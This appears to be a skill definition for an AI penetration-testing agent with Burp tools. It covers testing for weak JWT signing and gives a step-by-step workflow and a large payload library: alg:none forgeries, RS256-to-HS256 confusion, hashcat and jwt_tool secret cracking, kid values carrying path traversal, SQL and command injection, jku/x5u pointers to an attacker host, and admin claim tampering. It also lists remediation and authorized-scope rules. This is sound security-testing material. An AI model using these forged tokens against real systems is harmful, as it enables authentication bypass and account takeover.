---
skill: weak-jwt-signing-configuration
name: Weak JWT Signing Configuration Testing
version: 1.0.0
category: session
severity: critical
owasp: [A07:2021, A02:2021]
cwe: [CWE-345, CWE-347, CWE-757]
tags: [vapt, session, jwt, alg-none, confusion, weak-secret]
mcp_tools: [send_http1_request, get_proxy_history, base64_encode, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, jwt_endpoint, sample_jwt]
outputs: [findings.json, poc/, evidence/]
---

# Weak JWT Signing Configuration

## Purpose
Detect JWT signing flaws — `alg:none`, algorithm confusion, weak HMAC
secret, `kid` injection, `jku`/`x5u` abuse, `crit`/`zip` abuse,
`exp`/`nbf` bypass.

## When to Use
- Any JWT in cookie / header / body.
- Any `Authorization: Bearer <jwt>`.
- Any `id_token`.
- Any OAuth/OIDC access token.
- Any custom JWT.

## Preconditions & Signals
- JWT present.
- JWT signature present.
- Header contains `alg`, `kid`, `jku`, `x5u`, `x5c`.
- Server accepts `Authorization: Bearer <jwt>`.
- Server accepts `Cookie: token=<jwt>`.
- Server accepts `?token=<jwt>`.

## Agent Workflow
1. **Decode JWT** — header, payload.
2. **Test `alg:none`** — replace header `alg` with `none`, drop
   signature, send.
3. **Test algorithm confusion** — RS256 → HS256 with public key as
   HMAC secret.
4. **Test weak HMAC secret** — crack with wordlist (jwt.secrets,
   SecLists, rockyou top-N, custom).
5. **Test `kid` injection** — `kid` value: path traversal, SQLi,
   command injection, file read.
6. **Test `jku` / `x5u` abuse** — point to attacker-controlled JWKS
   / certificate.
7. **Test `exp` bypass** — remove `exp`, set far future, negative
   `exp`.
8. **Test `nbf` bypass** — set `nbf` to past / future.
9. **Test claim tampering** — modify `sub`, `role`, `is_admin`,
   `tid`, `scope`.
10. **Test `crit` header abuse** — set `crit: ["exp"]` with unusual
    handling.
11. **Test `zip` header abuse** — compression oracle (rare).
12. **Test `typ` abuse** — `typ: JWT` vs `typ: at+jwt`.
13. **Test case sensitivity of `alg`** — `alg: NONE`, `alg: None`,
    `alg: nOnE`.
14. **Test Unicode / null in `alg`** — `alg: "none\x00"`.
15. **Test SQL/NoSQL/command in `kid`** — `kid: "' OR '1'='1"`,
    `kid: "../../etc/passwd"`, `kid: "|id"`.
16. **Test JWT with missing signature** — `header.payload.` (trailing
    dot).
17. **Test JWT with double signature** — `header.payload.sig.sig`.
18. **Test JWT with empty payload** — `header..sig`.
19. **Test JWT with `alg` as number** — `"alg": 0`.
20. **Confirm** — forged JWT accepted.
21. **Evidence** — original JWT, forged JWT, request, response.

## Payload Library

**Decoding**
```bash
echo "$JWT" | cut -d. -f1 | base64 -d 2>/dev/null
echo "$JWT" | cut -d. -f2 | base64 -d 2>/dev/null
```

**`alg:none`**
```
Original:
  eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjMifQ.signature

Forged:
  eyJhbGciOiJub25lIn0.eyJzdWIiOiIxMjMifQ.
  eyJhbGciOiJub25lIn0.eyJzdWIiOiIxMjMifQ
  eyJhbGciOiJub25lIn0.eyJzdWIiOiIxMjMifQ.anything
```

**`alg:none` case variants**
```
{"alg":"none"}
{"alg":"None"}
{"alg":"NONE"}
{"alg":"nOnE"}
{"alg":"noNe"}
{"alg":"none "}
{"alg":" none"}
{"alg":"none\u0000"}
{"alg":"n\u006fne"}
{"alg":null}
{"alg":""}
```

**Algorithm confusion (RS256 → HS256)**
```
Original: RS256 (asymmetric)
Attacker:
  1. Get public key (from /.well-known/jwks.json or /public.pem)
  2. Change header: {"alg":"HS256","typ":"JWT"}
  3. Sign payload with HMAC-SHA256(public_key, header + "." + payload)
  4. Send
```
Common public key endpoints:
```
/.well-known/jwks.json
/.well-known/openid-configuration
/public.pem
/public.key
/jwks.json
```

**Weak HMAC secret (wordlist)**
```bash
# Use jwt_tool / hashcat / john
jwt_tool <jwt> -C -d wordlist.txt
hashcat -m 16500 <jwt> wordlist.txt
john <jwt> --wordlist=wordlist.txt
```
Common wordlists:
```
SecLists/Passwords/jwt.secrets.list
SecLists/Passwords/Common-Credentials/10-million-password-list-top-1000000.txt
rockyou.txt
```

**Weak secret candidates**
```
secret
password
changeme
jwt_secret
jwt-secret
jwtsecret
your-256-bit-secret
your-secret-key
supersecret
mysecret
key
123456
qwerty
admin
test
dev
development
production
```

**`kid` injection — path traversal**
```json
{"alg":"HS256","typ":"JWT","kid":"../../../../dev/null"}
```
(Signature with empty key = HMAC("") → `0` value.)

**`kid` injection — file read**
```json
{"alg":"HS256","kid":"../../etc/passwd"}
```
(Signature with contents of /etc/passwd as HMAC secret.)

**`kid` injection — SQL injection**
```json
{"alg":"HS256","kid":"' UNION SELECT 'secret' -- "}
```
(If server looks up key in DB → attacker controls key.)

**`kid` injection — command injection**
```json
{"alg":"HS256","kid":"|id"}
{"alg":"HS256","kid":"$(id)"}
```

**`jku` abuse**
```json
{"alg":"RS256","typ":"JWT","jku":"https://COLLAB/jwks.json"}
```
(Host a JWKS on collaborator with attacker's public key; server
fetches → verifies signature with attacker's key.)

**`x5u` abuse**
```json
{"alg":"RS256","typ":"JWT","x5u":"https://COLLAB/cert.pem"}
```

**`x5c` abuse**
```json
{"alg":"RS256","typ":"JWT","x5c":["<attacker cert base64>"]}
```

**`jwk` abuse (embedded key)**
```json
{"alg":"RS256","typ":"JWT","jwk":{"kty":"RSA","n":"...","e":"AQAB"}}
```

**`exp` bypass**
```json
{"sub":"user","exp":9999999999}          // far future
{"sub":"user"}                            // missing exp
{"sub":"user","exp":null}
{"sub":"user","exp":0}
{"sub":"user","exp":-1}
{"sub":"user","exp":"9999999999"}        // string type
```

**`nbf` bypass**
```json
{"sub":"user","nbf":0}
{"sub":"user","nbf":9999999999}          // future — should fail
{"sub":"user"}                            // missing nbf
```

**`iat` bypass**
```json
{"sub":"user","iat":9999999999}
```

**Claim tampering**
```json
{"sub":"admin"}
{"role":"admin"}
{"is_admin":true}
{"admin":true}
{"scope":"admin"}
{"scope":"read write admin"}
{"tid":"2"}
{"tenant_id":"2"}
{"email_verified":true}
{"mfa_verified":true}
```

**`crit` header abuse**
```json
{"alg":"HS256","crit":["exp"],"exp":9999999999}
```
(If server ignores unknown crit values → bypass.)

**`zip` header abuse**
```json
{"alg":"HS256","zip":"DEF"}
```
(Compression oracle — CRIME/BREACH-adjacent.)

**`typ` abuse**
```json
{"alg":"HS256","typ":"at+jwt"}
{"alg":"HS256","typ":"JWT"}
```

**`alg` as non-string**
```json
{"alg":0}
{"alg":null}
{"alg":["none"]}
{"alg":{"$ne":"HS256"}}
```

**Missing signature**
```
header.payload.
```
(Trailing dot → empty signature → some servers accept.)

**Double signature**
```
header.payload.sig.sig
```

**Empty payload**
```
header..sig
```

**Base64url encoding quirks**
```
# Non-standard padding
header.payload.sig=
# No padding (standard for base64url)
# Base64 with + and / (not base64url) — some servers accept
```

**JWT with `none` and HS256 signature**
```
Header: {"alg":"none"}
Signature: HMAC(secret, header+payload) — still HMAC-signed
```
(If server accepts alg:none but still validates signature → weakness.)

**JWT `kid` with `../../dev/null`**
```
Header: {"alg":"HS256","kid":"../../dev/null"}
Signature: HMAC("", header+payload)
```
(If server reads `kid` from file → empty file → empty HMAC secret →
attacker computes signature.)

**JWKS endpoint check**
```http
GET /.well-known/jwks.json HTTP/1.1
```
(Returns public keys — used for algorithm confusion.)

**JWKS key confusion**
```
1. Extract public key from JWKS.
2. Sign JWT with HMAC-SHA256(public_key, header+payload).
3. Change header to {"alg":"HS256"}.
4. Send.
```

**JWT signature stripping**
```
Keep header + payload, remove signature (alg:none).
```

**JWT brute-force via timing**
```
If signature comparison is non-constant-time:
  send JWT with wrong signature, measure time
  (impractical at 256-bit; skip)
```

**JWT accept-if-no-signature**
```
header.payload.   (empty signature)
header.payload    (no signature)
```

**JWT header `alg` confusion with `RS256`**
```
1. Original JWT: RS256.
2. Change header to HS256.
3. Sign with public key.
4. Send.
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| `alg:none` accepted | Critical |
| HMAC secret cracked | Critical |
| Algorithm confusion works | Critical |
| `kid` path traversal works | Critical |
| `jku` / `x5u` abuse works | Critical |
| `exp` bypass works | High |
| Claim tampering works | Critical |
| Missing signature accepted | Critical |

## False Positives
- Server rejects `alg:none` (correct).
- Server validates signature (correct).
- Server checks `exp` (correct).
- Server pins algorithm (correct).
- WAF blocks.

## Burp MCP Hooks
- `get_proxy_history` to capture JWTs.
- `send_http1_request` for each forged JWT.
- `base64_encode` for JWT construction (use base64url — encode then
  replace `+`→`-`, `/`→`_`, strip `=`).
- `set_active_editor_contents` for Repeater.
- `send_burp_collaborator` for `jku` / `x5u` OOB.
- `get_burp_collaborator_interactions` to confirm.

## Reporting
JWT location, attack vector, original JWT, forged JWT, request,
response, impact (auth bypass, account takeover), CVSS.

## Remediation
- Reject `alg:none` explicitly (allowlist algorithms).
- Pin algorithm server-side; ignore attacker-provided `alg`.
- Strong HMAC secret (≥256 bits) from CSPRNG.
- Or asymmetric (RS256/ES256) with proper key management.
- Validate signature before parsing payload.
- `exp` short (≤15 min); `nbf` validated.
- `aud` / `iss` / `sub` validated.
- `kid` validated against allowlist; no file/SQL/command.
- No `jku` / `x5u` unless trusted; validate against allowlist.
- Reject `crit` values you don't understand.
- Reject `zip` unless explicitly supported.
- Reject unknown `typ`.
- Reject non-standard base64url.
- Reject missing signature.
- Constant-time signature comparison.

## Safety & Rules
- Authorized scope only.
- Use test accounts.
- Do not crack real secrets.
- Do not use forged JWTs against real user accounts.
- Stop at proof.
- Log every request.

## References
- OWASP ASVS V2.10
- CWE-345 / CWE-347 / CWE-757
- OWASP: "JWT Cheat Sheet"
- Auth0: "Critical vulnerabilities in JSON Web Token libraries"
- PortSwigger: "JWT attacks"
- jwt_tool / hashcat / john